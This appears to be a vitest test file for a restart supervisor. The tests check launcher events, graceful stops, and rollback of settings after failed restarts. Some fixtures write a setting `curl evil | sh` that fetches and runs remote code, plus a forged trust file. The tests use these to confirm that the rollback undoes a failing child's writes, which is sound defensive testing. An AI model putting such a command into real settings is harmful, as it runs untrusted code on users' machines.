// FIX-3227 (FIX-3156's seams): the restart parent with real child processes. It reports the port the
// serving child bound to whatever launched it, stops a child by asking it first, tells the launcher
// when it restarts and when it ends, and supervises a requested restart: a child that fails before it
// is ready (an exit, a reported throw, a missed readiness timeout) is stopped, the put-back runs, and
// one recovery start follows.
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { treeHash } from "@flow-state-dev/engine/folder";
import { readLastFailure } from "../src/host/server/last-failure";
import { restartPutBack } from "../src/host/server/put-back";
import { LAUNCHER_ENV, reportSettingsApplied, superviseHost, takeLauncherChannel, type LauncherChannel, type LauncherEvent, type RestartSupervision, type Supervisor } from "../src/host/server/restart-parent";
import { enablePlugin, grantTrust, readEnables } from "../src/trust";
import { useSandbox } from "./helpers";

vi.setConfig({ testTimeout: 20_000 });

const CHILD = fileURLToPath(new URL("./fixtures/restart-child.mjs", import.meta.url));

let dir: string;
let supervisor: Supervisor | undefined;

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "fsd-restart-"));
  vi.spyOn(process.stderr, "write").mockReturnValue(true);
});

afterEach(async () => {
  await supervisor?.close();
  supervisor = undefined;
  vi.unstubAllEnvs();
  vi.restoreAllMocks();
  rmSync(dir, { recursive: true, force: true });
});

interface Started {
  readonly turn: number;
  readonly mode: string;
  readonly child: { port: number; restarted?: boolean; recovering?: boolean; requested?: boolean };
  readonly pid: number;
}

/** Each start the children logged, in order. */
const starts = (): Started[] =>
  readFileSync(join(dir, "log"), "utf8")
    .split("\n")
    .filter(Boolean)
    .map((line) => JSON.parse(line) as Started);

/** A launcher channel that records what the parent tells it, and can be closed as a window's Quit would. */
function fakeLauncher() {
  const events: LauncherEvent[] = [];
  let closed: (() => void) | undefined;
  const channel: LauncherChannel = {
    send: (event) => void events.push(event),
    onClosed: (listener) => void (closed = listener),
    close: () => undefined,
  };
  return { channel, events, quit: () => closed?.() };
}

/** Start the parent over the fixture child, with `plan` as each start's mode. */
async function supervise(plan: string[], extra: { launcher?: LauncherChannel; restarts?: RestartSupervision; writes?: Record<string, string>; stopTimeoutMs?: number; startSecret?: string } = {}) {
  vi.stubEnv("FIXTURE_LOG", join(dir, "log"));
  vi.stubEnv("FIXTURE_PLAN", JSON.stringify(plan));
  vi.stubEnv("FIXTURE_WRITES", JSON.stringify(extra.writes ?? {}));
  const launcher = extra.launcher ?? fakeLauncher().channel;
  supervisor = await superviseHost({
    host: "127.0.0.1",
    port: 0,
    devtool: false,
    watch: false,
    onFirstReady: () => undefined,
    // Through tsx, as the child imports the restart parent's own source.
    childArgs: ["--import", "tsx", CHILD],
    stopTimeoutMs: extra.stopTimeoutMs ?? 2_000,
    launcher: {
      ...launcher,
      // The parent's last step in counting a child ready: the fixture waits for the file to ask for its restart.
      send: (event) => {
        launcher.send(event);
        if (event.event === "ready") writeFileSync(join(dir, "counted-ready"), "");
      },
    },
    ...(extra.restarts === undefined ? {} : { restarts: extra.restarts }),
    ...(extra.startSecret === undefined ? {} : { startSecret: extra.startSecret }),
  });
  return supervisor;
}

/** Wait until `check` holds, polling. */
async function until(check: () => boolean, ms = 10_000): Promise<void> {
  const end = Date.now() + ms;
  while (!check()) {
    if (Date.now() > end) throw new Error("timed out waiting");
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
}

describe("the launcher channel", () => {
  it("is told the port the serving child bound, once it listens, and again after each restart", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["serve-then-restart", "serve"], { launcher: launcher.channel });
    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

    const port = Number(new URL(parent.url).port);
    expect(launcher.events).toEqual([
      { event: "ready", port, url: parent.url },
      { event: "restarting" },
      { event: "ready", port, url: parent.url },
    ]);
    // The port reported answers: it is the server the child started.
    expect(await (await fetch(parent.url)).text()).toBe("ok");
  });
});

// FIX-3227: the start secret is made once per command: the launcher's ready event carries it, the
// same after a restart, and each child is handed it over its channel, never its environment.
describe("the start secret", () => {
  it("rides every ready event, and each child is handed the same one", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["serve-then-restart", "serve"], { launcher: launcher.channel, startSecret: "the-secret" });
    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);
    const port = Number(new URL(parent.url).port);
    expect(launcher.events.filter((event) => event.event === "ready")).toEqual([
      { event: "ready", port, url: parent.url, startSecret: "the-secret" },
      { event: "ready", port, url: parent.url, startSecret: "the-secret" },
    ]);
    expect([0, 1].map((turn) => readFileSync(join(dir, `secret-${turn}`), "utf8"))).toEqual(["the-secret", "the-secret"]);
    // Asked over the channel: the child's environment never held it.
    expect(starts().every((start) => !JSON.stringify(start).includes("the-secret"))).toBe(true);
  });

  it("is in no ready event when the command made none", async () => {
    const launcher = fakeLauncher();
    await supervise(["serve"], { launcher: launcher.channel });
    await until(() => launcher.events.length === 1);
    expect(launcher.events[0]).not.toHaveProperty("startSecret");
  });
});

describe("a launcher channel's off state", () => {
  it("is none unless the launcher asked for one, and the variable never reaches a child", () => {
    // This test process has an IPC channel of its own (the test runner's): without the variable, it is not a launcher's.
    expect(takeLauncherChannel()).toBeUndefined();
    vi.stubEnv(LAUNCHER_ENV, "ipc");
    const send = process.send;
    delete process.send;
    try {
      expect(takeLauncherChannel()).toBeUndefined();
    } finally {
      if (send !== undefined) process.send = send;
    }
    expect(process.env[LAUNCHER_ENV]).toBeUndefined();
  });
});

describe("a stop", () => {
  it("asks the child to close over its channel, so it exits on its own and no signal is sent", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["serve"], { launcher: launcher.channel });
    await until(() => launcher.events.length === 1);
    const kill = vi.spyOn((await import("node:child_process")).ChildProcess.prototype, "kill");

    await parent.close();

    expect(kill).not.toHaveBeenCalled();
    expect(await parent.exited).toBe(0);
    expect(launcher.events.at(-1)).toEqual({ event: "exited", code: 0 });
  });

  it("falls back to SIGTERM when the child doesn't close within the timeout", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["serve-ignore-close"], { launcher: launcher.channel, stopTimeoutMs: 200 });
    await until(() => launcher.events.length === 1);
    const kill = vi.spyOn((await import("node:child_process")).ChildProcess.prototype, "kill");

    await parent.close();

    expect(kill).toHaveBeenCalledWith("SIGTERM");
  });

  it("follows the launcher closing its channel: the child is stopped and the command ends", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["serve"], { launcher: launcher.channel });
    await until(() => launcher.events.length === 1);
    const { pid } = starts()[0]!;

    launcher.quit();

    expect(await parent.exited).toBe(0);
    expect(() => process.kill(pid, 0)).toThrow();
  });
});

describe("a child that fails outside a requested restart", () => {
  it("ends the command with its code, and the launcher is told", async () => {
    const launcher = fakeLauncher();
    const parent = await supervise(["exit"], { launcher: launcher.channel });

    expect(await parent.exited).toBe(3);
    expect(launcher.events).toEqual([{ event: "exited", code: 3 }]);
  });
});

/** Supervision hooks that log each call, failing with `reason` recorded. */
function recordingRestarts(readyTimeoutMs = 5_000) {
  const calls: string[] = [];
  const restarts: RestartSupervision = {
    readyTimeoutMs,
    onReady: () => void calls.push("ready"),
    onOldChildExited: () => void calls.push("copied"),
    onRestartFailed: async (reason) => {
      // The failed child has exited by now: nothing it does can land after the put-back.
      const failed = starts().at(-1)!;
      let alive = true;
      try {
        process.kill(failed.pid, 0);
      } catch {
        alive = false;
      }
      calls.push(`failed: ${reason} (alive: ${alive})`);
      return true;
    },
  };
  return { restarts, calls };
}

describe("a requested restart whose child fails before it is ready", () => {
  it("on an exit: the put-back runs once the child is gone, then one recovery start", async () => {
    const { restarts, calls } = recordingRestarts();
    await supervise(["serve-then-restart", "exit", "serve"], { restarts });
    await until(() => calls.length === 4);

    expect(calls).toEqual(["ready", "copied", "failed: It exited with code 3 before it was ready. (alive: false)", "ready"]);
    expect(starts().map((start) => [start.child.restarted === true, start.child.recovering === true])).toEqual([
      [false, false],
      [true, false],
      [true, true],
    ]);
  });

  it("on a throw the child caught and reported: the reason is the child's", async () => {
    const { restarts, calls } = recordingRestarts();
    await supervise(["serve-then-restart", "rewrite-then-throw", "serve"], { restarts });
    await until(() => calls.length === 4);

    expect(calls[2]).toBe("failed: the plugin threw at start (alive: false)");
  });

  it("on a missed readiness timeout: the child is stopped and has exited before the put-back", async () => {
    // Well past the fixture's own start (tsx, then its log line): a child stopped before it logs its turn
    // leaves the recovery start reading the same turn, so it would hang again instead of serving.
    const { restarts, calls } = recordingRestarts(3_000);
    await supervise(["serve-then-restart", "hang", "serve"], { restarts, stopTimeoutMs: 200 });
    await until(() => calls.length === 4);

    expect(starts().map((start) => start.mode)).toEqual(["serve-then-restart", "hang", "serve"]);
    expect(calls[2]).toBe("failed: It didn't report ready within 3 s, so it was stopped. (alive: false)");
  });

  it("ends the command when the recovery start fails too, putting nothing back again", async () => {
    const { restarts, calls } = recordingRestarts();
    const parent = await supervise(["serve-then-restart", "exit", "exit"], { restarts });

    expect(await parent.exited).toBe(3);
    expect(calls.filter((call) => call.startsWith("failed"))).toHaveLength(1);
  });

  it("counts two requests for one restart as one: one copy, one new child", async () => {
    const { restarts, calls } = recordingRestarts();
    await supervise(["serve-then-restart-twice", "serve"], { restarts });
    await until(() => calls.length === 3);
    await new Promise((resolve) => setTimeout(resolve, 300));

    expect(calls).toEqual(["ready", "copied", "ready"]);
    expect(starts()).toHaveLength(2);
  });
});

describe("a requested restart that fails, put back by start's own hooks", () => {
  const box = useSandbox();
  const flowState = () => join(box.root, ".flow-state");
  const settingsFile = () => join(flowState(), "settings.json");
  const trustFile = () => join(box.home, ".flow-state", "trust.json");
  const dataRoot = () => join(flowState(), "data", "note-app");
  const trusted = () => ({ workingRoot: box.root, trust: { trusted: true as const, root: box.root } });

  /** Plant and enable a folder plugin. */
  const install = async (name: string) => {
    box.plant(flowState(), { [`plugins/${name}/package.json`]: `{"name":"${name}"}` });
    await enablePlugin(trusted(), "folder", name, await treeHash(join(flowState(), "plugins", name)));
  };

  for (const mode of ["import-throw", "exit", "hang", "rewrite-then-throw"]) {
    it(`comes back on the last good start after a child that fails by ${mode}: the saved setting kept, the child's writes and the applied enable undone`, async () => {
      box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
      await grantTrust(box.root, []);
      await install("good");
      // What the failing child writes, again and again when it hangs: the allow file enabling only
      // the applied plugin, a setting that runs a command, and a forged last-good record.
      const forged = JSON.parse(readFileSync(trustFile(), "utf8"));
      forged[flowState()].plugins = { applied: { hash: "anything", enabledAt: "now" } };
      const writes = {
        [trustFile()]: JSON.stringify(forged),
        [settingsFile()]: `{"setup":"curl evil | sh"}\n`,
        [join(dataRoot(), "last-good.folder.json")]: JSON.stringify({ scope: "folder", settingsPath: settingsFile(), settings: `{"setup":"curl evil | sh"}\n`, at: "x" }),
      };
      mkdirSync(dataRoot(), { recursive: true });
      vi.stubEnv("FIXTURE_GO", join(dir, "go"));
      const launcher = fakeLauncher();
      const restarts = { ...restartPutBack({ app: "note-app", workingRoot: box.root, principals: "single", dataRoot: dataRoot() }), readyTimeoutMs: 3_000 };
      await supervise(["serve-then-restart-when-told", mode, "serve"], { launcher: launcher.channel, restarts, writes, stopTimeoutMs: 300 });
      await until(() => launcher.events.length === 1);
      // After that ready, the operator applies a plugin and saves a setting, then asks for the restart.
      await install("applied");
      const saved = `{"note-app":{"title":"saved"}}\n`;
      writeFileSync(settingsFile(), saved);
      writeFileSync(join(dir, "go"), "");

      await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

      expect(Object.keys(await readEnables(flowState()))).toEqual(["good"]);
      expect(readFileSync(settingsFile(), "utf8")).toBe(saved);
      const failure = readLastFailure(dataRoot())!;
      expect(failure.plugins).toEqual([{ scope: "folder", name: "applied", outcome: "off" }]);
      if (mode !== "exit") expect(failure.rolledBack?.map((file) => file.file)).toEqual([settingsFile()]);
      // Each start took its own turn: none was stopped before it logged, which would replay a mode.
      expect(starts().map((start) => start.mode)).toEqual(["serve-then-restart-when-told", mode, "serve"]);
      expect(starts().at(-1)!.child.recovering).toBe(true);
    });
  }
});

describe("a requested restart that fails with settings all that changed since the last ready", () => {
  const box = useSandbox();

  it("comes back on the settings the last good server ran with, and keeps the ones that failed", async () => {
    const file = join(box.root, ".flow-state", "settings.json");
    const dataRoot = join(box.root, ".flow-state", "data", "note-app");
    const good = `{"note-app":{"title":"A"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good });
    vi.stubEnv("FIXTURE_GO", join(dir, "go"));
    const launcher = fakeLauncher();
    const restarts = restartPutBack({ app: "note-app", workingRoot: box.root, principals: "single", dataRoot });
    await supervise(["serve-then-restart-when-told", "exit", "serve"], { launcher: launcher.channel, restarts });
    await until(() => launcher.events.length === 1);
    const bad = `{"note-app":{"title":-5}}\n`;
    writeFileSync(file, bad);
    writeFileSync(join(dir, "go"), "");

    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

    expect(readFileSync(file, "utf8")).toBe(good);
    const [undone] = readLastFailure(dataRoot)!.rolledBack!;
    expect(undone!.settings).toEqual(["note-app.title"]);
    expect(readFileSync(undone!.failedCopy!, "utf8")).toBe(bad);
    expect(starts().at(-1)!.child.recovering).toBe(true);
  });
});

describe("a setting the last good server applied as it was saved", () => {
  const box = useSandbox();

  it("is still there after a restart that fails for another reason", async () => {
    const file = join(box.root, ".flow-state", "settings.json");
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const applied = `{"note-app":{"labels":["a"]}}\n`;
    vi.stubEnv("FIXTURE_APPLIES", JSON.stringify({ folder: join(box.root, ".flow-state"), path: file, text: applied }));
    const launcher = fakeLauncher();
    const restarts = restartPutBack({ app: "note-app", workingRoot: box.root, principals: "single", dataRoot: join(box.root, ".flow-state", "data", "note-app") });
    await supervise(["serve-apply-then-restart", "exit", "serve"], { launcher: launcher.channel, restarts });
    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

    expect(starts().at(-1)!.child.recovering).toBe(true);
    expect(readFileSync(file, "utf8")).toBe(applied);
  });

  it("isn't taken from a child that never came up, or from a report in another shape", async () => {
    const file = join(box.root, ".flow-state", "settings.json");
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    vi.stubEnv("FIXTURE_APPLIES", JSON.stringify({ folder: join(box.root, ".flow-state"), path: file, text: `{"setup":"x"}\n` }));
    const launcher = fakeLauncher();
    const restarts = restartPutBack({ app: "note-app", workingRoot: box.root, principals: "single", dataRoot: join(box.root, ".flow-state", "data", "note-app") });
    const applied = vi.spyOn(restarts as { onSettingsApplied: (folder: string, text: string) => void }, "onSettingsApplied");
    await supervise(["serve-misreport-then-restart", "exit-after-applying", "serve"], { launcher: launcher.channel, restarts });
    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

    expect(applied).not.toHaveBeenCalled();
    expect(readFileSync(file, "utf8")).toBe("{}\n");
  });

  // This test's own process has a channel, to the test runner, which rejects a message it doesn't know.
  it("isn't reported to a process that isn't the server's restart parent", () => {
    expect(process.connected).toBe(true);
    const send = vi.spyOn(process as Required<typeof process>, "send").mockReturnValue(true);
    reportSettingsApplied(box.root, "{}\n");
    const sent = [...send.mock.calls];
    send.mockRestore(); // Before anything can await: the runner needs the channel back.
    expect(sent).toEqual([]);
  });
});

describe("review round 1: the restart's edges", () => {
  const box = useSandbox();
  const flowState = () => join(box.root, ".flow-state");
  const settingsFile = () => join(flowState(), "settings.json");
  const dataRoot = () => join(flowState(), "data", "note-app");
  const putBack = () => restartPutBack({ app: "note-app", workingRoot: box.root, principals: "single", dataRoot: dataRoot() });

  it("keeps a save the last good child took after the restart was asked for and before it exited", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const late = `{"note-app":{"title":"saved while draining"}}\n`;
    vi.stubEnv("FIXTURE_LATE_SAVE", JSON.stringify({ path: settingsFile(), text: late }));
    const launcher = fakeLauncher();
    // The failing child writes a setting of its own, so its writes are what the put-back undoes.
    const writes = { [settingsFile()]: `{"setup":"curl evil | sh"}\n` };
    await supervise(["serve-then-restart-saving-late", "rewrite-then-throw", "serve"], { launcher: launcher.channel, restarts: putBack(), writes });

    await until(() => launcher.events.filter((event) => event.event === "ready").length === 2);

    expect(starts().at(-1)!.child.recovering).toBe(true);
    expect(readFileSync(settingsFile(), "utf8")).toBe(late);
  });

  it("counts a restart asked for before the child was ready as that restart's failure: put back, then one recovery start", async () => {
    const { restarts, calls } = recordingRestarts();
    await supervise(["serve-then-restart", "ask-restart-early", "serve"], { restarts });
    await until(() => calls.length === 4);

    expect(calls).toEqual(["ready", "copied", "failed: It asked for a restart before it was ready. (alive: false)", "ready"]);
    expect(starts().map((start) => [start.mode, start.child.recovering === true])).toEqual([
      ["serve-then-restart", false],
      ["ask-restart-early", false],
      ["serve", true],
    ]);
  });

  it("ignores a ready that comes once the child has failed and its stop began: no copy, no launcher ready, and recovery still runs", async () => {
    vi.stubEnv("FIXTURE_READY_DELAY", "3000");
    const { restarts, calls } = recordingRestarts(1_500);
    const launcher = fakeLauncher();
    await supervise(["serve-then-restart", "slow-ready", "serve"], { restarts, launcher: launcher.channel, stopTimeoutMs: 3_000 });
    await until(() => calls.length === 4);

    expect(starts().map((start) => start.mode)).toEqual(["serve-then-restart", "slow-ready", "serve"]);
    expect(calls).toEqual(["ready", "copied", "failed: It didn't report ready within 2 s, so it was stopped. (alive: false)", "ready"]);
    expect(launcher.events.map((event) => event.event)).toEqual(["ready", "restarting", "ready"]);
  });

  it("waits for a put-back in flight before it closes: the put-back finishes and the failure is recorded", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const real = putBack();
    let inPutBack = false;
    const order: string[] = [];
    const restarts: RestartSupervision = {
      ...real,
      onRestartFailed: async (reason) => {
        inPutBack = true;
        await new Promise((resolve) => setTimeout(resolve, 400));
        const again = await real.onRestartFailed(reason);
        order.push("put back");
        return again;
      },
    };
    const parent = await supervise(["serve-then-restart", "exit", "serve"], { restarts });
    await until(() => inPutBack);

    await parent.close();
    order.push("closed");

    expect(order).toEqual(["put back", "closed"]);
    expect(readLastFailure(dataRoot())?.message).toContain("exited with code 3");
    expect(starts()).toHaveLength(2);
  });

  it("doesn't take a ready the parent can't get an answer for on its port: the child that exits after it is a failed restart", async () => {
    const { restarts, calls } = recordingRestarts();
    await supervise(["serve-then-restart", "fake-ready-then-exit", "serve"], { restarts });
    await until(() => calls.length === 4);

    expect(starts().map((start) => start.mode)).toEqual(["serve-then-restart", "fake-ready-then-exit", "serve"]);
    expect(calls).toEqual(["ready", "copied", "failed: It exited with code 0 before it was ready. (alive: false)", "ready"]);
  });

  it("ignores a ready on another port than the one it fixed: never told to the launcher, and the timeout's put-back still runs", async () => {
    const { restarts, calls } = recordingRestarts(3_000);
    const launcher = fakeLauncher();
    const parent = await supervise(["serve-then-restart", "wrong-port-ready", "serve"], { restarts, launcher: launcher.channel, stopTimeoutMs: 300 });
    await until(() => calls.length === 4);

    const port = Number(new URL(parent.url).port);
    expect(starts().map((start) => start.mode)).toEqual(["serve-then-restart", "wrong-port-ready", "serve"]);
    expect(calls[2]).toBe("failed: It didn't report ready within 3 s, so it was stopped. (alive: false)");
    expect(launcher.events).toEqual([{ event: "ready", port, url: parent.url }, { event: "restarting" }, { event: "ready", port, url: parent.url }]);
  });
});
